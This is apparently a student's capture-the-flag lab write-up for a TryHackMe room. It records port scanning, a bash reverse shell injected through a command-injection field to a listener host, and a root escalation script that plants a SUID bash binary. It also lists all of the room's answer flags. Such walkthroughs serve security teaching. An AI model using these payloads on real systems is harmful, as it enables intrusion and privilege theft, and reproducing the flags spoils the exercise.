# Lab 5: Penetration Testing Walkthrough — SQ1: The Unwinnable Game

## 1. Target Information
* **Platform:** TryHackMe
* **Room Name:** SQ1: The Unwinnable Game
* **Room URL:** `https://tryhackme.com/room/sq1theunwinnablegame`
* **Difficulty:** Easy
* **Target IP:** `10.48.187.144`
* **Operating System:** Linux (Ubuntu)[cite: 7]

---

## 2. Methodology
This assessment followed a standard penetration testing lifecycle:
1. **Reconnaissance & Enumeration:** Identifying open ports, running services, and hidden web endpoints.
2. **Vulnerability Analysis & Exploitation (Foothold):** Inspecting client-side logic, bypassing application restrictions, and gaining initial remote access.
3. **Post-Exploitation & Lateral Movement:** Enumerating local files, credentials, and user privileges to move across user accounts.
4. **Privilege Escalation:** Identifying misconfigurations, scheduled tasks, or writable scripts executed by privileged users to gain `root` access.

---

## 3. Step-by-Step Walkthrough

### Phase 1: Reconnaissance & Enumeration
Performed a TCP port scan using Nmap against `10.48.187.144` to discover exposed services[cite: 7]:

```bash
nmap 10.48.187.144
```

* **Findings:**
  * `22/tcp` — `ssh` (open)
  * `31337/tcp` — `Elite` / HTTP web portal ("The Yeti's Ransom Portal")[cite: 7, 8]

![Nmap Scan Output](<screenshots/Screenshot 2026-12-06 222058.png>)[cite: 7]

---

### Phase 2: Initial Foothold (Flag 1 & Flag 2)
Navigated to `http://10.48.187.144:31337` and inspected the client-side game/requests rather than playing the unwinnable click game normally[cite: 8, 9].

* **Vulnerability Identified:** Client-side score trust / scoreboard bypass led to `/vault` (`http://10.48.187.144:31337/vault`), exposing Flag 1, and command injection in the **File recovery** household input field allowed remote code execution as the `relay` user[cite: 9, 10].
* **Exploitation:** Submitted a reverse shell payload in the file recovery input field while listening with Netcat on `12345`[cite: 10, 11]:

```bash
# AttackBox listener
nc -l -p 12345
```

```bash
# Reverse shell payload injected via the File recovery field
bash -i >& /dev/tcp/10.48.164.248/12345 0>&1
```

![Yeti Ransom Portal](<screenshots/Screenshot 2026-12-06 222214.png>)[cite: 8]
![Vault Flag 1](<screenshots/Screenshot 2026-12-06 222420.png>)[cite: 9]
![File Recovery Payload and Shell ID](<screenshots/Screenshot 2026-12-06 223611.png>)[cite: 10]
![User Flag 2](<screenshots/Screenshot 2026-12-06 223735.png>)[cite: 11]

* **Flag 1:** `THM{never_trust_a_client_side_scoreboard}`[cite: 9, 10]
* **Flag 2:** `THM{the_stream_gives_up_its_files}`[cite: 11]

---

### Phase 3: Lateral Movement (Flag 3 & Flag 4)
Enumerated directories on the target and checked `/opt/cypher-stream` to find additional flags and credentials for the `operator` account[cite: 12, 13, 14].

```bash
cd /opt/cypher-stream
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
```

* **Findings:** Read `flag_enum.txt` for Flag 3, inspected `keygen.py` to see how `operator_password()` derives the `operator` password from the hostname and `ROTATION_SALT`, ran `python3 keygen.py` to generate the password (`88986b5ea2e6d9c5`), switched to `operator`, and read `~/operator.txt` for Flag 4[cite: 12, 13, 14].

![Enumeration and Flag 3](<screenshots/Screenshot 2026-12-06 223958.png>)[cite: 12]
![Keygen Script](<screenshots/Screenshot 2026-12-06 224110.png>)[cite: 13]
![Operator Shell and Flag 4](<screenshots/Screenshot 2026-12-06 224342.png>)[cite: 14]

* **Flag 3:** `THM{the_key_was_hiding_in_the_comments}`[cite: 12]
* **Flag 4:** `THM{same_recipe_every_time}`[cite: 14]

---

### Phase 4: Privilege Escalation to Root (Flag 5)
As `operator`, created `~/maintenance/pwn.sh` to create a SUID bash binary (`/tmp/rb`) and copy `/root/root.txt` to `/tmp/root.txt` once the maintenance script runs[cite: 4, 15].

```bash
mkdir -p ~/maintenance
cat >~/maintenance/pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rb
chmod 4755 /tmp/rb
cp /root/root.txt /tmp/root.txt
chmod 644 /tmp/root.txt
EOF
chmod +x ~/maintenance/pwn.sh
```

After execution created `/tmp/rb`, launched the privileged shell and read the final flag[cite: 15]:

```bash
/tmp/rb -p
id
cat /tmp/root.txt
```

![Initial pwn.sh Command Entry](<screenshots/Screenshot 2026-12-06 225437.png>)[cite: 5]
![Root Privilege Escalation and Flag 5](<screenshots/Screenshot 2026-12-06 225659.png>)[cite: 15]

* **Flag 5 (Root):** `THM{the_yeti_trusted_too_soon}`[cite: 15]

---

## 4. Summary of Captured Flags

| Milestone | Flag Value |
| :--- | :--- |
| **Flag 1** | `THM{never_trust_a_client_side_scoreboard}` |
| **Flag 2** | `THM{the_stream_gives_up_its_files}` |
| **Flag 3** | `THM{the_key_was_hiding_in_the_comments}` |
| **Flag 4** | `THM{same_recipe_every_time}` |
| **Flag 5 (Root)** | `THM{the_yeti_trusted_too_soon}`[cite: 9, 10, 11, 12, 14, 15] |
